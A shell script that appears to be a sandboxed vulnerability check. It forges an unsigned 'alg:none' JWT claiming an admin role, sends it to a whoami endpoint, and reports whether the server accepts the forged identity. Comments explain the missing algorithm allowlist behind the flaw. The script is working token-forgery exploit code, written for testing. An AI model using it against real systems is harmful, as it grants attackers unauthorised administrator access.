#!/bin/sh
# G03 — Token forgery via alg:none.
# updateAuthenticatedUsers (lib/insecurity.ts:40-51) calls jwt.verify with NO
# algorithm allowlist -> jws.verify reads `alg` from the attacker-controlled
# header (jws/index.js:95-101) and jwa's "none" verifier returns (signature==='')
# (jwa/index.js:72-76). whoami then gates on security.verify = jws.verify, which
# accepts the same alg:none token (lib/insecurity.ts:28). A header {"alg":"none"}
# with an empty signature is accepted, the forged identity is cached in tokenMap
# and /rest/user/whoami echoes it back.
set -u
BASE="${SANDBOX_BASE_URL:?missing SANDBOX_BASE_URL}"

# base64url WITHOUT line wrapping: some base64 impls wrap at 76 cols and would
# inject a newline into the token -> corrupt cookie. tr -d '\n' removes it.
b64url() { printf '%s' "$1" | base64 | tr -d '\n' | tr '+/' '-_' | tr -d '='; }

h=$(b64url '{"alg":"none","typ":"JWT"}')
p=$(b64url '{"data":{"id":999,"email":"forged@attacker.test","role":"admin"}}')
token="$h.$p."   # trailing dot = empty signature

echo "REQUEST : GET $BASE/rest/user/whoami  Cookie: token=<forged alg:none>"
echo "TOKEN   : $token"

resp=$(curl -s "$BASE/rest/user/whoami" --cookie "token=$token") || { echo "curl failed"; exit 2; }
echo "RESPONSE: $resp"

email=$(printf '%s' "$resp" | jq -r '.user.email // empty' 2>/dev/null)
role=$(printf '%s' "$resp" | jq -r '.user.role // empty' 2>/dev/null)

if [ "$email" = "forged@attacker.test" ] && [ "$role" = "admin" ]; then
  echo "[VULN] alg:none forged token accepted -> server returned attacker-controlled identity (role=admin)"
  exit 0
fi

echo "defense held (forged identity not reflected)"
exit 3
